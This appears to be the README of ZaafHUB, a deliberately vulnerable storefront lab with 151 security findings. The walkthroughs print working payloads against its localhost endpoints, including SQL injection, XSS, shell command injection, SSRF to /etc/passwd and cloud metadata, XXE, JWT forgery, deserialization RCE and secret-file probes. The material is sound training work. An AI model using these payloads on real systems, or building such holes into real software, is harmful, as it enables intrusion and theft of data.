# ZaafHUB — a vulnerable storefront with 151 findings

ZaafHUB is a fictional e-commerce store called **Northstar Supply**. To a shopper it looks like a small, carefully made home-goods shop: a hero, categories, product pages, a bag, checkout, order history and an account area. To a security researcher it is a deliberately broken application with **151 findings across 14 categories**.

There is no playground and no map. The storefront is the map. The only place that admits this is the **research desk** under the account area, where findings, flags, points and the leaderboard live.

![Northstar Supply home page](writeup/01-home.png)

> Everything here is intentionally insecure. Run it on localhost or an isolated network. Do not expose it to the public internet.

## Contents

- [What a visitor sees](#what-a-visitor-sees)
- [Where the findings are](#where-the-findings-are)
- [Architecture](#architecture)
- [Running the lab](#running-the-lab)
- [Scoring and flags](#scoring-and-flags)
- [Category breakdown](#category-breakdown)
- [Coverage and realism](#coverage-and-realism)
- [Walkthroughs](#walkthroughs)
- [Mobile app](#mobile-app)
- [Verification](#verification)
- [Solution guide](#solution-guide)
- [Design notes](#design-notes)

## What a visitor sees

The main navigation is a normal store: **Shop all**, **Carry**, **Desk**, **Audio**, **Our story**, search, account and bag. There is no “challenge”, “XSS” or “SQL injection” item anywhere.

![Shop collection](writeup/02-shop.png)

Product pages include descriptions, stock, quantity, reviews, materials, shipping information and a real review form. Reviews are published instantly — and rendered as HTML.

![Commuter Pack product page](writeup/03-product.png)

The bag, checkout and order confirmation are fully clickable. Checkout is a demo: no card data is collected, but the order flow and totals behave like a real store.

![Bag](writeup/04-cart.png)

![Checkout](writeup/05-checkout.png)

Search looks like a normal product search. The result summary is inserted with `innerHTML`, which is one of the places worth investigating.

![Search results](writeup/06-search.png)

The account area holds saved addresses, order history and the research programme entry point.

![Account area](writeup/07-account.png)

## Where the findings are

The research desk is linked from the account page and the footer (“Security research”). It shows:

- current points and completion,
- every finding grouped by category and difficulty,
- a flag input for each finding,
- the leaderboard and a short explanation of the programme.

It intentionally publishes **no hints and no endpoints**. A researcher has to explore the storefront, read the API traffic, tamper with requests and find the bug before the flag means anything.

![Research desk](writeup/08-research-desk.png)

Flags use the form `ZAF{FINDING-ID}`. Many findings also solve automatically when the vulnerable behaviour is triggered, so a correct exploit immediately updates the points.

![Accepted finding](writeup/09-finding-accepted.png)

## Architecture

| Part                            | Technology                        | Purpose                                             |
| ------------------------------- | --------------------------------- | --------------------------------------------------- |
| `apps/api`                      | Node.js, Express 5, `node:sqlite` | Storefront API, vulnerable handlers, scoring engine |
| `apps/web`                      | React 19, Vite, React Router      | Storefront, checkout, account and research desk     |
| `apps/mobile`                   | Expo / React Native               | Real shopping app with a hidden research section    |
| `packages/shared`               | TypeScript                        | Shared model types                                  |
| `scripts/verify-challenges.mjs` | Node                              | End-to-end exploit runner for all 151 findings      |

The API is mounted twice: the friendly storefront paths (`/api/products`, `/api/auth/login`, `/api/orders/:id`) and the lab paths (`/api/lab/...`) hit the same handlers. The UI uses the friendly paths.

Player identity comes from the `x-player` header or the `zh_player` cookie. Progress is stored in `.data/lab-progress.json`.

## Running the lab

Requires Node.js 24 or later.

```sh
npm ci
npm run build
npm start
```

Open <http://127.0.0.1:8790>. For development:

```sh
npm run dev    # API :8790 + Vite :5175
```

Mobile:

```sh
npm run mobile:ios
# or
npm run mobile:android
```

## Scoring and flags

- Each finding has a difficulty: Easy 10, Medium 25, Hard 50, Expert 100 points.
- Flags are `ZAF{FINDING-ID}`, for example `ZAF{DEFAULT-CREDENTIALS}`.
- Submit a flag at the research desk or with:

```sh
curl -X POST http://127.0.0.1:8790/api/challenges/sqli-login-bypass/flag \
  -H 'content-type: application/json' \
  -H 'x-player: hunter' \
  -d '{"flag":"ZAF{SQLI-LOGIN-BYPASS}"}'
```

- Most handlers call the scoring engine when the exploit fires, so you do not always need the flag text.
- The score board is public; progress is per player id.

## Category breakdown

| Category                   | Findings | Max points |
| -------------------------- | -------: | ---------: |
| SQL & NoSQL Injection      |       13 |        480 |
| Cross-Site Scripting       |       13 |        545 |
| Command Injection & SSTI   |        9 |        320 |
| Authentication & Session   |       17 |        420 |
| Access Control (IDOR/BOLA) |       11 |        355 |
| Business Logic             |       11 |        365 |
| Files & Paths              |       11 |        290 |
| SSRF & Network             |        9 |        385 |
| API & GraphQL              |       11 |        265 |
| Cache & HTTP               |       12 |        475 |
| Cryptography               |        7 |        220 |
| Deserialization            |        6 |        350 |
| Mobile                     |        9 |        245 |
| Information Disclosure     |       12 |        165 |

The complete catalogue with titles, difficulty and points is in [`CHALLENGES.md`](CHALLENGES.md). The OWASP Top 10 / CWE mapping and a realism note are in [`COVERAGE.md`](COVERAGE.md).

## Coverage and realism

ZaafHUB covers all ten OWASP Top 10 2021 categories and adds XSS, business logic, API, cache, mobile and deserialization findings. SQL injection is a real in-memory SQLite injection, command injection executes a real shell, SSTI evaluates real JavaScript, XSS is rendered in the browser/WebView, SSRF performs a real fetch, and IDOR/BOLA read real seeded records. Request smuggling and the cache proxy are modelled in-process; the endpoint still receives a real CL/TE conflict and uses `X-Smuggled` to mark the winning parser. See [`COVERAGE.md`](COVERAGE.md) for the full matrix.

## Walkthroughs

The full answer key for every finding is in [`SOLUTIONS.md`](SOLUTIONS.md). The sections below show representative attacks and how they fit into the storefront narrative.

### 1. SQL injection in the sign-in form

The login handler builds the query with string concatenation:

```http
POST /api/auth/login
Content-Type: application/json

{"username":"' OR 1=1--","password":"x"}
```

The response returns the administrator account. The same weakness appears in catalogue search (`UNION`), lookup (`blind` and `time-based`), sorting (`ORDER BY`) and a second-order profile query.

```sh
curl 'http://127.0.0.1:8790/api/products?search=%27%20UNION%20SELECT%20999%2C%27zh-sqli-union%27%2C%27ZH-SQLI-UNION%27%2C%27Leaked%27%2C1%2C1%2C%27Injected%20row%27%2C%27flag%27--'
```

Expected: a synthetic `ZH-SQLI-UNION` row and the finding `sqli-union-search`.

### 2. Cross-site scripting in reviews and search

The product page renders review bodies as HTML. Publish this as a review:

```html
<img src="x" onerror="alert(1)" />
```

The review executes immediately for every visitor. The storefront search page has a DOM XSS sink in its result header, and the API also contains reflected, attribute, SVG, JSONP, header and CSP variants.

### 3. Command injection in the shipping tools

Small operational endpoints power the demo store:

```sh
curl 'http://127.0.0.1:8790/api/ping?host=127.0.0.1%3B%20id'
```

`uid=...` in the output confirms shell execution. DNS lookup and backup naming use the same pattern. A blind variant hides output and expects a callback to `/api/hit/cmdi`.

### 4. Server-side template injection

The order-greeting template evaluates expressions:

```sh
curl 'http://127.0.0.1:8790/api/ssti?name=%7B%7B7*7%7D%7D'
# Hello 49!
```

Escalate to the environment:

```sh
curl 'http://127.0.0.1:8790/api/ssti/rce?name=process.env.ZH_SSTI_FLAG'
```

### 5. IDOR and BOLA

Order, invoice and profile ids are sequential and ownership is never checked:

```sh
curl http://127.0.0.1:8790/api/orders/1002
curl http://127.0.0.1:8790/api/invoices/1002
curl http://127.0.0.1:8790/api/users/3
curl http://127.0.0.1:8790/api/mobile/orders/1003
```

The UI is signed in as `demo`, so changing the id in the URL or a request is enough.

### 6. JWT abuse

The JWT verifier accepts three classic mistakes: `alg=none`, the secret `zaafhub`, and `kid` path traversal. A forged admin token is accepted by:

```sh
curl 'http://127.0.0.1:8790/api/jwt/profile?token=<forged>'
```

Three separate findings cover the three bugs.

### 7. SSRF and XXE

```sh
curl 'http://127.0.0.1:8790/api/fetch?url=file:///etc/passwd'
curl 'http://127.0.0.1:8790/api/fetch?url=http://169.254.169.254/latest/meta-data/'
curl 'http://127.0.0.1:8790/api/fetch?url=gopher://127.0.0.1:6379/_INFO'
```

The XML importer expands external entities:

```sh
curl -X POST http://127.0.0.1:8790/api/xml \
  -H 'content-type: application/xml' \
  --data-binary '<!DOCTYPE x [<!ENTITY f SYSTEM "file:///etc/passwd">]><x>&f;</x>'
```

### 8. Business logic: prices, coupons and race conditions

The checkout trusts the client total, the cart trusts the client price, and gift-card updates are not atomic:

```sh
curl -X POST http://127.0.0.1:8790/api/shop/cart \
  -H 'content-type: application/json' \
  -d '{"id":2,"price":1}'

curl -X POST http://127.0.0.1:8790/api/shop/checkout \
  -H 'content-type: application/json' \
  -d '{"total":1,"currency":"JPY"}'

curl -X POST http://127.0.0.1:8790/api/shop/gift-card \
  -H 'content-type: application/json' -d '{"code":"GIFT-1001"}' &
curl -X POST http://127.0.0.1:8790/api/shop/gift-card \
  -H 'content-type: application/json' -d '{"code":"GIFT-1001"}' &
wait
```

### 9. Cache poisoning, deception and smuggling

The shared cache ignores `X-Forwarded-Host`:

```sh
curl -H 'X-Forwarded-Host: evil.example' http://127.0.0.1:8790/api/cache/page
curl http://127.0.0.1:8790/api/cache/page
```

`account.css` stores private account data as a cacheable CSS file. The smuggling lab models a front-end/back-end parser disagreement and uses `X-Smuggled` to mark the winning parser:

```http
POST /api/smuggle HTTP/1.1
Host: 127.0.0.1:8790
Content-Length: 2
Transfer-Encoding: chunked
X-Smuggled: 1

{}
```

### 10. Deserialization

```sh
curl -X POST http://127.0.0.1:8790/api/deserialize/merge \
  -H 'content-type: application/json' \
  -d '{"__proto__":{"polluted":"yes"}}'

curl -X POST http://127.0.0.1:8790/api/deserialize/node \
  -H 'content-type: application/json' \
  -d '{"rce":"_$$ND_FUNC$$_function(){return 7*7}()"}'
```

PHP, Java, YAML and JSON prototype variants are also present.

### 11. Information disclosure

```sh
curl http://127.0.0.1:8790/.env
curl http://127.0.0.1:8790/.git/HEAD
curl http://127.0.0.1:8790/backup.zip
curl http://127.0.0.1:8790/logs/app.log
curl http://127.0.0.1:8790/api/debug
curl http://127.0.0.1:8790/api/actuator/env
```

`/api/boom` returns a full stack trace by design.

## Mobile app

The Expo client is a real shop: home, catalogue, product detail, bag, checkout and account. It uses the same API. The account screen contains the research entry point and the mobile-category findings.

![Mobile home](writeup/10-mobile-home.png)

![Mobile shop](writeup/11-mobile-shop.png)

![Mobile research](writeup/12-mobile-research.png)

The mobile attack surface includes a hardcoded API key, insecure local storage, verbose logs, an exported debug activity, backup leakage, certificate-pinning bypass, BOLA and WebView XSS.

## Verification

```sh
npm test
```

This runs unit tests, provider routing tests, pairing tests and the full 151-finding exploit suite. The expected ending is:

```text
Solved 151/151 (151 checks)
```

Browser tests:

```sh
npx playwright install chromium
npm run test:e2e
```

They cover the storefront home page, product-to-checkout flow, search rendering, research-desk flag submission, and the mobile viewport.

Regenerate documentation:

```sh
npm run docs:writeup      # screenshots
npm run docs:challenges   # docs/CHALLENGES.md
npm run docs:solutions    # docs/SOLUTIONS.md
```

## Solution guide

[`SOLUTIONS.md`](SOLUTIONS.md) contains a reproduction note for every finding, grouped by category. It is the answer key — read it after trying the storefront.

## Design notes

- The storefront deliberately contains no “lab” navigation. The only challenge UI is the research desk, reached through the account/footer.
- Upload endpoints accept JSON (`name`, `content`) rather than multipart so every exploit is reproducible with curl.
- Request smuggling is modelled in one process with a real CL/TE header conflict and an `X-Smuggled` marker; it teaches the parser disagreement without requiring a second proxy.
- All data is fictional and stored locally. No payment is collected.

Happy hunting.
